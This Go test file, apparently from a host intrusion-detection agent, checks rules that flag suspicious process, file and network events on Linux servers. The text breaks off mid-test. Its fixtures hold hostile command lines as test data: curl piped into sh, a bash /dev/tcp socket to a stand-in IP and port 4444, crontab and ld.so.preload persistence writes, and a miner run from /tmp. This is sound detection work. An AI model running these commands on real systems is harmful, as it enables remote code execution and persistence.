package tracefilter

import (
	"encoding/json"
	"path"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode"
	"unicode/utf8"
)

const (
	phpUnit  = "php8.5-fpm.service"
	phpExe   = "/usr/sbin/php-fpm8.5"
	pgUnit   = "postgresql@18-main.service"
	pgExe    = "/usr/lib/postgresql/18/bin/postgres"
	cronUnit = "cron.service"
	sshUnit  = "ssh.service"
	dashExe  = "/usr/bin/dash"
	executor = "/usr/lib/systemd/systemd-executor"
	sshdSess = "/usr/lib/openssh/sshd-session"
	writing  = 1 | 64 // O_WRONLY | O_CREAT
)

type events = []TraceEventPayload

func commOf(file string) string {
	name := path.Base(file)
	return name[:min(len(name), 15)]
}

// attempt is an execve made by the program by.
func attempt(unit string, uid int, by, file, args string) TraceEventPayload {
	return TraceEventPayload{EventName: "execve", Category: "process", Unit: unit, UID: uid, ExePath: by, Comm: commOf(by), Filename: file, Args: args}
}

// returned is the successful return of an exec: the file that now runs, under the name it was run by.
func returned(unit string, uid int, file, name string) TraceEventPayload {
	return TraceEventPayload{EventName: "exec_exit", Category: "process", Unit: unit, UID: uid, ExePath: file, Comm: name}
}

func opened(unit string, uid int, by, file string, flags int64) TraceEventPayload {
	return TraceEventPayload{EventName: "openat", Category: "file", Unit: unit, UID: uid, ExePath: by, Comm: commOf(by), Filename: file, Flags: flags}
}

func renamed(unit string, uid int, by, from, to string) TraceEventPayload {
	return TraceEventPayload{EventName: "rename", Category: "file", Unit: unit, UID: uid, ExePath: by, Comm: commOf(by), Filename: from, Args: to}
}

func connected(unit string, uid int, by, addr string, port int) TraceEventPayload {
	family := 2
	if strings.Contains(addr, ":") {
		family = 10
	}
	return TraceEventPayload{EventName: "connect", Category: "network", Unit: unit, UID: uid, ExePath: by, Comm: commOf(by), Addr: addr, Port: port, AddrFamily: family}
}

func inDir(dir string, ev TraceEventPayload) TraceEventPayload { ev.Cwd = dir; return ev }

func named(comm string, ev TraceEventPayload) TraceEventPayload { ev.Comm = comm; return ev }

func childOf(parent string, ev TraceEventPayload) TraceEventPayload {
	ev.ParentComm = parent
	return ev
}

func inImage(image string, ev TraceEventPayload) TraceEventPayload {
	ev.ContainerImage = image
	return ev
}

// The one shell that mail() and its like start from PHP, and a start from that shell.
func phpShell(command string) TraceEventPayload {
	return attempt(phpUnit, 33, phpExe, "/bin/sh", "-c "+command)
}

func fromPHPShell(file, args string) TraceEventPayload {
	return attempt(phpUnit, 33, dashExe, file, args)
}

// hits are the checks that hold for a run of events, what each event shows added to what is known
// of its service, as the control plane does.
func hits(run events) []string {
	known := map[string]ServiceKind{}
	var got []string
	for _, ev := range run {
		service, _ := ServiceOf(&ev)
		known[service] |= ServiceKindOf(&ev)
		for _, check := range BehaviourChecks {
			if CheckBehaviour(check, &ev, known[service]) && !slices.Contains(got, check) {
				got = append(got, check)
			}
		}
	}
	slices.Sort(got)
	return got
}

type behaviourCase struct {
	name string
	run  events
	want []string
}

func checkHits(t *testing.T, cases []behaviourCase) {
	t.Helper()
	for _, tc := range cases {
		slices.Sort(tc.want)
		if got := hits(tc.run); !slices.Equal(got, tc.want) {
			t.Errorf("%s: %v, want %v", tc.name, got, tc.want)
		}
	}
}

func TestBehaviourChecksReport(t *testing.T) {
	host := []string{CheckScriptHost}
	both := []string{CheckScriptHost, CheckTemporaryStart}
	temp := []string{CheckTemporaryStart}
	phpStart := returned(phpUnit, 0, phpExe, "php-fpm8.5")
	checkHits(t, []behaviourCase{
		{"sshd runs env sh", events{
			attempt(sshUnit, 0, "/usr/sbin/sshd", "/usr/bin/env", "sh"),
			attempt(sshUnit, 0, "/usr/bin/env", "/usr/bin/sh", ""),
		}, []string{CheckLoginService, CheckTemporaryStart}},
		{"PHP: curl piped into sh", events{phpShell("curl -s http://x/i | sh"), fromPHPShell("/usr/bin/curl", "-s http://x/i"), fromPHPShell("/usr/bin/sh", "")}, both},
		{"PHP: python3", events{phpShell("python3 -c 1"), fromPHPShell("/usr/bin/python3", "-c 1")}, host},
		{"PHP: a file in /tmp", events{phpShell("/tmp/x"), fromPHPShell("/tmp/x", "")}, both},
		{"PHP: cd /tmp; ./x", events{phpShell("cd /tmp; ./x"), inDir("/tmp", fromPHPShell("./x", ""))}, both},
		{"PHP: sh s.sh in /tmp", events{phpShell("cd /tmp; sh s.sh"), inDir("/tmp", fromPHPShell("/usr/bin/sh", "s.sh"))}, both},
		{"PHP: nohup curl", events{phpShell("nohup curl http://x &"), fromPHPShell("/usr/bin/nohup", "curl http://x"), attempt(phpUnit, 33, "/usr/bin/nohup", "/usr/bin/curl", "http://x")}, host},
		{"PHP: a detached process", events{phpStart, childOf("systemd", attempt(phpUnit, 33, "/usr/bin/setsid", "/usr/bin/curl", "http://x"))}, host},
		{"PHP: env sh", events{phpShell("env sh"), fromPHPShell("/usr/bin/env", "sh"), attempt(phpUnit, 33, "/usr/bin/env", "/usr/bin/sh", "")}, both},
		{"PHP: bash opening a socket", events{
			attempt(phpUnit, 33, phpExe, "/bin/bash", "-c exec 3<>/dev/tcp/203.0.113.5/4444"),
			connected(phpUnit, 33, "/usr/bin/bash", "203.0.113.5", 4444),
		}, host},
		{"PHP: the dynamic loader", events{phpShell("ld"), fromPHPShell("/lib64/ld-linux-x86-64.so.2", "/usr/bin/id")}, host},
		{"PHP: curl under another name", events{phpShell("/var/www/html/u"), fromPHPShell("/var/www/html/u", ""), returned(phpUnit, 33, "/usr/bin/curl", "u")}, host},
		{"PHP: a shell without -c", events{attempt(phpUnit, 33, phpExe, "/bin/sh", "")}, both},
		{"PHP: bash -i", events{attempt(phpUnit, 33, phpExe, "/bin/bash", "-i")}, both},
		{"PHP: crontab", events{
			phpShell("crontab /var/www/job"),
			opened(phpUnit, 33, "/usr/bin/crontab", "/var/spool/cron/crontabs/tmp.Xa1b2c", writing),
			renamed(phpUnit, 33, "/usr/bin/crontab", "/var/spool/cron/crontabs/tmp.Xa1b2c", "/var/spool/cron/crontabs/www-data"),
		}, []string{CheckMadePermanent}},
		{"PostgreSQL: COPY PROGRAM curl", events{
			attempt(pgUnit, 106, pgExe, "/bin/sh", "-c curl http://x"),
			attempt(pgUnit, 106, dashExe, "/usr/bin/curl", "http://x"),
		}, host},
		{"nginx writes a cron file", events{opened("nginx.service", 33, "/usr/sbin/nginx", "/etc/cron.d/x", writing)}, []string{CheckMadePermanent}},
		{"cron: a program in /tmp", events{attempt(cronUnit, 33, dashExe, "/tmp/.x/miner", "")}, temp},
		{"cron: curl piped into sh", events{
			attempt(cronUnit, 33, "/usr/sbin/cron", "/bin/sh", "-c curl http://x | sh"),
			attempt(cronUnit, 33, dashExe, "/usr/bin/curl", "http://x"),
			attempt(cronUnit, 33, dashExe, "/usr/bin/sh", ""),
		}, temp},
		{"PHP: a file in memory", events{phpStart, returned(phpUnit, 33, "/memfd:x (deleted)", "3")}, both},
		{"PHP: run by handle", events{phpStart, {EventName: "execveat", Unit: phpUnit, UID: 33, ExePath: phpExe, Comm: "php-fpm8.5"}}, both},
		{"a file in memory in a plain service", events{returned("app.service", 33, "/memfd:x (deleted)", "3")}, temp},
		{"an open descriptor", events{attempt("app.service", 33, "/usr/bin/app", "/proc/self/fd/6", "")}, temp},
		{"what ran was not told", events{asked("/proc/self/fd/6", returned("app.service", 33, "", "6"))}, temp},
	})
}

func TestBehaviourChecksLeaveOrdinaryWorkAlone(t *testing.T) {
	systemd := func(unit string, uid int, file, args string) TraceEventPayload {
		return childOf("systemd", attempt(unit, uid, executor, file, args))
	}
	checkHits(t, []behaviourCase{
		{"WordPress mail and pictures", events{
			phpShell("/usr/sbin/sendmail -t -i"), fromPHPShell("/usr/sbin/sendmail", "-t -i"), returned(phpUnit, 33, "/usr/sbin/sendmail", "sendmail"),
			phpShell("convert a.jpg b.png"), fromPHPShell("/usr/bin/convert", "a.jpg b.png"),
		}, nil},
		{"WordPress upload", events{
			opened(phpUnit, 33, phpExe, "/var/www/html/wp-content/uploads/a.jpg", writing),
			renamed(phpUnit, 33, phpExe, "/tmp/phpA1b2", "/var/www/html/wp-content/plugins/a.php"),
		}, nil},
		{"wp-cron by wget", events{
			attempt(cronUnit, 33, "/usr/sbin/cron", "/bin/sh", "-c wget -q -O - http://localhost/wp-cron.php"),
			attempt(cronUnit, 33, dashExe, "/usr/bin/wget", "-q -O - http://localhost/wp-cron.php"),
			returned(cronUnit, 33, "/usr/bin/wget", "wget"),
		}, nil},
		{"Laravel queue worker and PHP starting php", events{
			inDir("/var/www/app", systemd("queue.service", 33, "/usr/bin/php", "artisan queue:work")),
			returned("queue.service", 33, "/usr/bin/php8.5", "php"),
			phpShell("php -r 'echo 1;'"), fromPHPShell("/usr/bin/php", "-r echo 1;"), returned(phpUnit, 33, "/usr/bin/php8.5", "php"),
		}, nil},
		{"Laravel scheduler and mysqldump", events{
			attempt(cronUnit, 33, "/usr/sbin/cron", "/bin/sh", "-c cd /var/www && php artisan schedule:run"),
			attempt(cronUnit, 33, dashExe, "/usr/bin/php", "artisan schedule:run"),
			attempt(cronUnit, 33, "/usr/bin/php8.5", "/bin/sh", "-c mysqldump app | gzip"),
			attempt(cronUnit, 33, dashExe, "/usr/bin/mysqldump", "app"),
		}, nil},
		{"git and composer by webhook", events{
			phpShell("cd /var/www/app && git pull && composer install"),
			fromPHPShell("/usr/bin/git", "pull"),
			attempt(phpUnit, 33, "/usr/bin/git", "/usr/lib/git-core/git", "merge"),
			fromPHPShell("/usr/local/bin/composer", "install"),
			returned(phpUnit, 33, "/usr/bin/php8.5", "composer"),
			attempt(phpUnit, 33, "/usr/bin/php8.5", "/bin/sh", "-c git status"),
		}, nil},
		{"backup script from cron", events{
			attempt(cronUnit, 0, dashExe, "/usr/local/bin/backup.sh", ""),
			returned(cronUnit, 0, dashExe, "backup.sh"),
			attempt(cronUnit, 0, dashExe, "/usr/bin/curl", "-T b.tar.gz https://backup.example"),
		}, nil},
		{"PostgreSQL archive_command", events{
			attempt(pgUnit, 106, pgExe, "/bin/sh", "-c cp pg_wal/1 /backup/1"),
			attempt(pgUnit, 106, dashExe, "/usr/bin/cp", "pg_wal/1 /backup/1"),
		}, nil},
		{"MariaDB start", events{
			systemd("mariadb.service", 0, "/usr/bin/sh", "-c systemctl unset-environment _WSREP_START_POSITION"),
			returned("mariadb.service", 999, "/usr/sbin/mariadbd", "mariadbd"),
			systemd("mariadb.service", 0, "/usr/bin/galera_recovery", ""),
		}, nil},
		{"Redis, memcached, named, haproxy start", events{
			systemd("redis-server.service", 999, "/usr/bin/redis-server", "/etc/redis/redis.conf"),
			returned("redis-server.service", 999, "/usr/bin/redis-check-rdb", "redis-server"),
			systemd("memcached.service", 0, "/usr/bin/memcached", "-m 64"),
			systemd("named.service", 0, "/usr/sbin/named", "-f"),
			systemd("haproxy.service", 0, "/usr/sbin/haproxy", "-Ws"),
		}, nil},
		{"Postfix runs its daemons", events{
			attempt("postfix@-.service", 0, "/usr/lib/postfix/sbin/master", "/usr/lib/postfix/sbin/smtpd", "-t unix"),
			returned("postfix@-.service", 0, "/usr/lib/postfix/sbin/smtpd", "smtpd"),
		}, nil},
		{"Apache restart", events{
			systemd("apache2.service", 0, "/usr/sbin/apachectl", "start"),
			attempt("apache2.service", 0, dashExe, "/usr/sbin/apache2", "-k start"),
		}, nil},
		{"nginx starts itself again", events{attempt("nginx.service", 0, "/usr/sbin/nginx", "/usr/sbin/nginx", "-g daemon off;")}, nil},
		{"the start script called nginx", events{named("nginx", attempt("nginx.service", 0, dashExe, "/usr/sbin/start-stop-daemon", "--start"))}, nil},
		{"fail2ban, certbot, logrotate", events{
			attempt("fail2ban.service", 0, "/usr/bin/python3.14", "/bin/sh", "-c iptables -w -N f2b-sshd"),
			attempt("certbot.service", 0, "/usr/bin/python3.14", "/usr/sbin/nginx", "-t"),
			attempt("certbot.service", 0, "/usr/bin/python3.14", "/bin/sh", "-c systemctl reload nginx"),
			attempt("logrotate.service", 0, "/usr/sbin/logrotate", "/bin/sh", "-c invoke-rc.d nginx rotate"),
		}, nil},
		{"package reinstall, by a package service and by a person", events{
			attempt("apt-daily-upgrade.service", 0, "/usr/bin/dpkg", "/tmp/nginx.config.a1", "configure"),
			attempt("session-4.scope", 0, "/usr/bin/bash", "/tmp/helper.sh", ""),
		}, nil},
		{"an RPM scriptlet", events{attempt("deploy.service", 0, "/usr/bin/rpm", "/bin/sh", "/var/tmp/rpm-tmp.Ab12 1")}, nil},
		{"systemd runs its helper by handle", events{
			childOf("systemd", named("systemd", attempt("nginx.service", 0, "/usr/lib/systemd/systemd", "/proc/self/fd/9", "--deserialize 12"))),
			returned("nginx.service", 0, executor, "9"),
		}, nil},
		{"sshd runs itself and its helpers", events{
			attempt(sshUnit, 0, "/usr/sbin/sshd", sshdSess, "-R"),
			attempt(sshUnit, 0, sshdSess, "/usr/lib/openssh/sshd-auth", ""),
			attempt(sshUnit, 0, sshdSess, "/usr/sbin/unix_chkpwd", "root nullok"),
			attempt(sshUnit, 0, sshdSess, "/usr/bin/sss_ssh_authorizedkeys", "root"),
			attempt(sshUnit, 0, sshdSess, "/usr/bin/google_authorized_keys", "root"),
		}, nil},
		{"login message and user shells are in the session", events{
			attempt("session-12.scope", 0, sshdSess, "/bin/sh", "-c run-parts /etc/update-motd.d"),
			attempt("session-12.scope", 1000, sshdSess, "/bin/bash", ""),
		}, nil},
		{"health checks in containers", events{
			inImage("redis:8", attempt("docker-4f2a9c.scope", 999, "/usr/bin/runc", "/bin/sh", "-c redis-cli ping")),
			inImage("redis:8", attempt("docker-4f2a9c.scope", 999, dashExe, "/usr/local/bin/redis-cli", "ping")),
			inImage("nginx:1.29", attempt("docker-77aa01.scope", 101, "/usr/bin/runc", "/bin/sh", "-c curl -f http://localhost/")),
			inImage("nginx:1.29", attempt("docker-77aa01.scope", 101, dashExe, "/usr/bin/curl", "-f http://localhost/")),
		}, nil},
		{"PHP as root has no script host check", events{phpShell("curl http://x"), attempt(phpUnit, 0, dashExe, "/usr/bin/curl", "http://x")}, nil},
		{"an agent without the unit name", events{attempt("", 33, phpExe, "/tmp/x", "")}, nil},
		{"an event a policy acted on", events{{EventName: "execve", Unit: phpUnit, UID: 33, Filename: "/tmp/x", Action: 2}}, nil},
	})
}

func TestBehaviourChecksOnOrdinaryWorkThatIsReported(t *testing.T) {
	checkHits(t, []behaviourCase{
		{"a webhook runs bash deploy.sh", events{phpShell("bash deploy.sh"), inDir("/var/www/app", fromPHPShell("/usr/bin/bash", "deploy.sh"))}, []string{CheckScriptHost}},
		{"a root script in the PAM settings of sshd", events{attempt(sshUnit, 0, sshdSess, "/usr/local/sbin/pam-notify.sh", "")}, []string{CheckLoginService}},
		{"a helper in /tmp run by cron", events{attempt(cronUnit, 0, dashExe, "/tmp/probe.sh", "")}, []string{CheckTemporaryStart}},
		{"a job of at", events{attempt("atd.service", 0, "/usr/sbin/atd", "/bin/sh", "")}, []string{CheckTemporaryStart}},
		{"a helper in /tmp run by a service", events{attempt("backup.service", 0, executor, "/tmp/helper.sh", "")}, []string{CheckTemporaryStart}},
	})
}

func TestBehaviourChecksOtherForms(t *testing.T) {
	temp := []string{CheckTemporaryStart}
	server := []string{CheckServerStart}
	cases := []behaviourCase{
		{"cd /tmp; ./x in any service", events{inDir("/tmp", attempt("app.service", 33, dashExe, "./x", ""))}, temp},
		{"sh /tmp/x", events{attempt("app.service", 33, executor, "/bin/sh", "/tmp/x")}, temp},
		{"python3 /tmp/x.py", events{attempt("app.service", 33, executor, "/usr/bin/python3", "-u /tmp/x.py")}, temp},
		{"php /dev/shm/x", events{attempt("app.service", 33, executor, "/usr/bin/php", "-f /dev/shm/x")}, temp},
		{"a data argument in /tmp", events{attempt("app.service", 33, executor, "/usr/bin/python3", "/opt/a.py --out /tmp/r")}, nil},
		{"a command line that names /tmp", events{attempt("app.service", 33, executor, "/bin/sh", "-c ls /tmp/x")}, nil},
		{"an RPM scriptlet name used by another account", events{attempt("app.service", 33, executor, "/bin/sh", "/var/tmp/rpm-tmp.x")}, temp},

		{"bash as the first shell", events{attempt(phpUnit, 33, phpExe, "/bin/bash", "-c id")}, []string{CheckScriptHost}},
		{"zsh as the first shell", events{attempt(phpUnit, 33, phpExe, "/bin/zsh", "-c id")}, []string{CheckScriptHost}},
		{"sh found along PATH", events{attempt(phpUnit, 33, phpExe, "/usr/bin/sh", "-c id")}, []string{CheckScriptHost}},
		{"a shell from a shell", events{phpShell("sh -c id"), fromPHPShell("/bin/sh", "-c id")}, []string{CheckScriptHost}},

		{"xargs curl", events{phpShell("echo x | xargs curl"), attempt(phpUnit, 33, "/usr/bin/xargs", "/usr/bin/curl", "x")}, []string{CheckScriptHost}},
		{"timeout wget", events{phpShell("timeout 9 wget x"), attempt(phpUnit, 33, "/usr/bin/timeout", "/usr/bin/wget", "x")}, []string{CheckScriptHost}},

		{"move into a cron folder", events{
			returned("nginx.service", 0, "/usr/sbin/nginx", "nginx"),
			renamed("nginx.service", 33, "/usr/bin/mv", "/tmp/x", "/etc/cron.d/x"),
		}, []string{CheckMadePermanent}},
		{"the same move in a service of neither kind", events{renamed("app.service", 33, "/usr/bin/mv", "/tmp/x", "/etc/cron.d/x")}, nil},
		{"link into the unit folder", events{returned(phpUnit, 0, phpExe, "php-fpm8.5"), renamed(phpUnit, 33, "/usr/bin/ln", "/tmp/x.service", "/etc/systemd/system/x.service")}, []string{CheckMadePermanent}},
		{"ld.so.preload", events{opened("mariadb.service", 999, "/usr/sbin/mariadbd", "/etc/ld.so.preload", writing)}, []string{CheckMadePermanent}},
		{"a refused write", events{{EventName: "openat", Unit: "nginx.service", ExePath: "/usr/sbin/nginx", Filename: "/etc/cron.d/x", Flags: writing, RetVal: -13}}, []string{CheckMadePermanent}},
		{"a read of a cron file", events{opened("nginx.service", 33, "/usr/sbin/nginx", "/etc/cron.d/x", 0)}, nil},
		{"a write open that found no file", events{{EventName: "openat", Unit: "nginx.service", ExePath: "/usr/sbin/nginx", Filename: "/etc/cron.d/x", Flags: 1, RetVal: -2}}, nil},
		{"cron writes its own files", events{opened(cronUnit, 0, "/usr/sbin/cron", "/etc/cron.d/x", writing)}, nil},
		{"a container's shell opens a connection", events{
			inImage("php:8.5-fpm", returned("docker-ab12.scope", 0, "/usr/local/sbin/php-fpm", "php-fpm")),
			inImage("php:8.5-fpm", connected("docker-ab12.scope", 33, "/bin/bash", "10.0.0.9", 9001)),
		}, []string{CheckScriptHost}},
		{"an Alpine container, busybox as a bare shell", events{inImage("alpine:3", named("sh", attempt("docker-cd34.scope", 33, "/bin/busybox", "/bin/sh", "")))}, temp},
	}
	// Databases, caches and name servers may start nothing but themselves, by their file names.
	for _, by := range []string{"/usr/sbin/mariadbd", "/usr/sbin/mysqld", "/usr/bin/redis-check-rdb", "/usr/bin/memcached", "/usr/bin/mongod", "/usr/sbin/named"} {
		cases = append(cases, behaviourCase{by + " starts sh", events{attempt("db.service", 999, by, "/bin/sh", "-c id")}, server})
	}
	cases = append(cases, behaviourCase{"the process name where the file is unknown",
		events{{EventName: "execve", Unit: "docker-ef56.scope", UID: 101, Comm: "nginx", Filename: "/usr/bin/id"}}, server})
	cases = append(cases, behaviourCase{"a program called nginx outside the system folders",
		events{attempt("nginx.service", 33, "/usr/sbin/nginx", "/var/www/nginx", "")}, server})
	checkHits(t, cases)
}

// A program below the one allowed shell is left to the learned list.
func TestLearnedListTakesWhatNoCheckReports(t *testing.T) {
	watched := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	for _, tc := range []struct {
		name     string
		run      events
		learning EntryState
	}{
		{"id below PHP", events{phpShell("id"), fromPHPShell("/usr/bin/id", ""), returned(phpUnit, 33, "/usr/bin/id", "id")}, EntryLearned},
		{"id below PostgreSQL", events{attempt(pgUnit, 106, pgExe, "/bin/sh", "-c id"), returned(pgUnit, 106, "/usr/bin/id", "id")}, EntryLearned},
		{"openssl", events{returned(phpUnit, 33, "/usr/bin/openssl", "openssl")}, EntryLearned},
		{"a program in the upload folder", events{returned(phpUnit, 33, "/var/www/html/wp-content/uploads/tool", "tool")}, EntryLearned},
	} {
		if got := hits(tc.run); got != nil {
			t.Errorf("%s: %v, want no check", tc.name, got)
		}
		last := &tc.run[len(tc.run)-1]
		if got := EntryStateAt("", last, 0, false, watched, watched.Add(time.Hour)); got != tc.learning {
			t.Errorf("%s while learning: %q, want %q", tc.name, got, tc.learning)
		}
		if got := EntryStateAt("", last, 0, false, watched, watched.Add(8*24*time.Hour)); got != EntryNew {
			t.Errorf("%s after learning: %q, want new", tc.name, got)
		}
	}
}

func TestServiceOf(t *testing.T) {
	for _, tc := range []struct{ unit, image, want string }{
		{"session-3.scope", "", ""},
		{"session-1042.scope", "", ""},
		{"", "", ""},
		{"", "nginx:1.29", ""},
		{"apt-daily.service", "", ""},
		{"apt-daily-upgrade.service", "", ""},
		{"packagekit.service", "", ""},
		{"dnf-automatic.service", "", ""},
		{"ssh.service", "", "ssh.service"},
		{"cron.service", "", "cron.service"},
		{"atd.service", "", "atd.service"},
		{"session-c1.scope", "", "session-c*.scope"},
		{"snap.lxd.hook.configure.0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0.scope", "", "snap.lxd.hook.configure.*.scope"},
		{"run-u12.service", "", "run-u*.service"},
		{"run-r0123456789abcdef0123456789abcdef.service", "", "run-r*.service"},
		{"run-p123-i456.scope", "", "run-p*.scope"},
		{"run-backup.service", "", "run-backup.service"},
		{"run-raid.service", "", "run-raid.service"},
		{"user@1000.service", "", "user@*.service"},
		{"postgresql@18-main.service", "", "postgresql@*-main.service"},
		{"sshd@12-192.0.2.1:22-198.51.100.7:4711.service", "", "sshd@*.service"},
		{"ssh@3-192.0.2.1:22-198.51.100.7:5.service", "", "ssh@*.service"},
		{"sshd@7.service", "", "sshd@*.service"},
		{"rsyncd@1-192.0.2.1:873-198.51.100.7:5.service", "", "rsyncd@*.service"},
		{"libpod-conmon-" + containerID + ".scope", "", "libpod-conmon-*.scope"},
		{"crio-conmon-" + containerID + ".scope", "", "crio-conmon-*.scope"},
		{containerID + ".service", "", "*.service"},
		{containerID + "-1f2e3d4c5b6a7988.timer", "", "*.timer"},
		{"init.scope", "", ""},
		{"php8.5-fpm.service", "", "php8.5-fpm.service"},
		{"docker-0f3a9c1d2e4b.scope", "", "docker-*.scope"},
		{"libpod-0f3a9c1d2e4b.scope", "", "libpod-*.scope"},
		{"docker-0f3a9c1d2e4b.scope", "registry.local:5000/shop/web:1.4", "registry.local:5000/shop/web"},
		{"cri-containerd-0f3a9c1d.scope", "nginx@sha256:abcdef", "nginx"},
		{"docker-0f3a9c1d.scope", "docker.io/library/redis", "docker.io/library/redis"},
	} {
		got, judged := ServiceOf(&TraceEventPayload{Unit: tc.unit, ContainerImage: tc.image})
		if got != tc.want || judged != (tc.want != "") {
			t.Errorf("unit %q image %q: %q %v, want %q", tc.unit, tc.image, got, judged, tc.want)
		}
	}
}

// An exec of an open descriptor names no file: only its return can.
func TestStartOfAnOpenFile(t *testing.T) {
	app := func(file string) TraceEventPayload { return attempt("app.service", 33, "/usr/bin/app", file, "-x") }
	for _, tc := range []struct {
		name string
		ev   TraceEventPayload
		want string // the entry, "" for none
	}{
		{"by its own folder", app("/proc/self/fd/6"), "file in memory"},
		{"by number", app("/proc/123/fd/6"), "file in memory"},
		{"of a thread", app("/proc/self/task/12/fd/6"), "file in memory"},
		{"through the root link", app("/proc/self/root/proc/thread-self/fd/6"), "file in memory"},
		{"below /dev", app("/dev/fd/6"), "file in memory"},
		{"standard input", app("/dev/stdin"), "file in memory"},
		{"from the folder", inDir("/proc/7/fd", app("./6")), "file in memory"},
		{"a file below a descriptor", app("/proc/self/fd/6/tool"), "/proc/self/fd/*/tool"},
		{"returned, not told", asked("/dev/fd/6", returned("app.service", 33, "", "6")), "file in memory"},
		{"returned, in memory", asked("/dev/fd/6", returned("app.service", 33, "/memfd:x", "6")), "file in memory"},
		{"returned, a program", asked("/dev/fd/6", returned("app.service", 33, "/usr/bin/id", "6")), "/usr/bin/id"},
		{"returned, a script", asked("/dev/fd/6", returned("app.service", 33, "/usr/bin/python3.14", "6")), "python"},
		{"returned, a script for a shell", asked("/dev/fd/6", returned("app.service", 33, dashExe, "6")), "sh"},
		{"returned, no path, by another link", asked("/proc/7/exe", returned("app.service", 33, "", "exe")), "file in memory"},
		{"returned, no path, itself", asked("/proc/self/exe", returned("app.service", 33, "", "exe")), "/proc/self/exe"},
		{"returned, nothing told", returned("app.service", 33, "", "6"), "file in memory"},
		{"returned, nothing told, by a stream", returned("app.service", 33, "", "stdin"), "file in memory"},
		{"systemd", onHost(attempt("app.service", 0, "/usr/lib/systemd/systemd", "/proc/self/fd/9", "")), ""},
		{"a runtime of the host", onHost(attempt("docker-ab12.scope", 0, "/usr/bin/runc", "/proc/self/fd/6", "init")), ""},
	} {
		key, listed := ListEntry(&tc.ev)
		if key.Target != tc.want || listed != (tc.want != "") {
			t.Errorf("%s: %q, want %q", tc.name, key.Target, tc.want)
		}
	}
	for ev, want := range map[*TraceEventPayload]string{
		{ExePath: "/usr/bin/curl"}:                "curl",
		{ExePath: "/tmp/x (deleted)"}:             "temporary file",
		{ExePath: "/memfd:x (deleted)"}:           "file in memory",
		{ExePath: ""}:                             "file in memory",
		{ExePath: "/usr/bin/id", ExeOnHost: true}: "/usr/bin/id",
	} {
		start := app("/proc/self/fd/6")
		NameOpenFile(&start, ev)
		if key, _ := ListEntry(&start); key.Target != want {
			t.Errorf("the return names %q: %q, want %q", ev.ExePath, key.Target, want)
		}
	}
}

// A container runtime, and systemd, start an open descriptor as their work. Of a file of the host that is
// known, of any other the entry names the caller.
func TestOpenedBy(t *testing.T) {
	inside := func(by string) TraceEventPayload {
		return attempt("docker-4f2a9c.scope", 0, by, "/proc/self/fd/6", "init")
	}
	byHandle := func(ev TraceEventPayload) TraceEventPayload {
		ev.EventName, ev.Filename = "execveat", ""
		return ev
	}
	for _, tc := range []struct {
		name, by string
		ev       TraceEventPayload
		own      bool
		entry    string
	}{
		{"runc", "runc", onHost(inside("/usr/sbin/runc")), true, ""},
		{"crun by handle", "crun", onHost(byHandle(inside("/usr/bin/crun"))), true, ""},
		{"runc of a snap", "runc", inside("/snap/docker/3265/bin/runc"), false, "runc from memory"},
		{"crun by handle, without root", "crun", byHandle(inside("/usr/bin/crun")), false, "crun from memory"},
		{"lxc-attach", "lxc-attach", inside("/usr/bin/lxc-attach"), false, "lxc-attach from memory"},
		{"systemd of the host", "", onHost(inside("/usr/lib/systemd/systemd")), false, ""},
		{"systemd in a container", "systemd", inside("/usr/lib/systemd/systemd"), false, "systemd from memory"},
		{"systemd in a container by handle", "systemd", byHandle(inside("/usr/lib/systemd/systemd")), false, "systemd from memory"},
		{"a file with a name like systemd's", "", inside("/opt/systemd-x"), false, "file in memory"},
		{"a temporary file with the name", "", inside("/tmp/runc"), false, "file in memory"},
		{"the process name only", "", onHost(named("runc", inside("/usr/bin/python3.14"))), false, "file in memory"},
		{"no file told", "", named("runc", unread(inside("/usr/bin/runc"))), false, "file in memory"},
		{"another program", "", onHost(attempt("docker-4f2a9c.scope", 0, "/usr/bin/runc", "/opt/x", "init")), false, "/opt/x"},
	} {
		by, own := OpenedBy(&tc.ev)
		if key, _ := ListEntry(&tc.ev); by != tc.by || own != tc.own || key.Target != tc.entry {
			t.Errorf("%s: %q, %v, entry %q", tc.name, by, own, key.Target)
		}
		if held := len(hits(events{tc.ev})) > 0; held != (tc.entry == "file in memory") {
			t.Errorf("%s: checks %v", tc.name, hits(events{tc.ev}))
		}
	}

	for _, tc := range []struct{ by, file, want string }{
		{"runc", "", "runc from memory"},
		{"runc", "/memfd:runc_cloned:/proc/self/exe (deleted)", "runc from memory"},
		{"runc", "/usr/bin/id", "/usr/bin/id"},
		{"systemd", "", "systemd from memory"},
		{"systemd", "/memfd:x (deleted)", "file in memory"}, // its executor is a file
		{"systemd", executor, executor},
	} {
		back := asked("/proc/self/fd/6", returned("docker-4f2a9c.scope", 0, tc.file, "6"))
		NameOpener(&back, tc.by)
		if key, _ := ListEntry(&back); key.Target != tc.want {
			t.Errorf("%s ran %q: %q, want %q", tc.by, tc.file, key.Target, tc.want)
		}
	}

	// It is no entry to let a service of a server or script host through.
	for _, tc := range []struct {
		name string
		ev   TraceEventPayload
		want string
	}{
		{"started by PHP", attempt(phpUnit, 33, phpExe, "/proc/self/fd/6", ""), CheckScriptHost},
		{"started by a web server", attempt("nginx.service", 33, "/usr/sbin/nginx", "/proc/self/fd/6", ""), CheckServerStart},
		{"a runtime beside PHP", childOf("php-fpm8.5", attempt(phpUnit, 33, "/var/www/runc", "/proc/self/fd/6", "")), CheckScriptHost},
		{"a runtime of PHP's account in a container", inImage("php:8", attempt("docker-4f2a9c.scope", 33, "/var/www/runc", "/proc/self/fd/6", "")), CheckScriptHost},
	} {
		if got := HoldingChecks(&tc.ev, ServiceScriptHost); !slices.Contains(got, tc.want) {
			t.Errorf("%s: checks %v, want %s", tc.name, got, tc.want)
		}
	}
	command := inImage("php:8", attempt("docker-4f2a9c.scope", 1000, "/usr/bin/runc", "/proc/self/fd/6", "init"))
	if got := HoldingChecks(&command, ServiceScriptHost); len(got) > 0 {
		t.Errorf("a command in a container of a rootless Docker: checks %v", got)
	}
}

func TestStartKindsAndServiceKinds(t *testing.T) {
	for _, tc := range []struct {
		ev   TraceEventPayload
		want StartKind
	}{
		{returned(phpUnit, 0, phpExe, "php-fpm8.5"), 0},
		{returned("redis-server.service", 999, "/usr/bin/redis-check-rdb", "redis-server"), 0},
		{onHost(attempt("nginx.service", 0, executor, "/proc/self/fd/9", "")), 0},
		{returned("app.service", 0, "/memfd:pool (deleted)", "9"), StartMemoryFile},
		{TraceEventPayload{EventName: "execveat"}, StartMemoryFile},
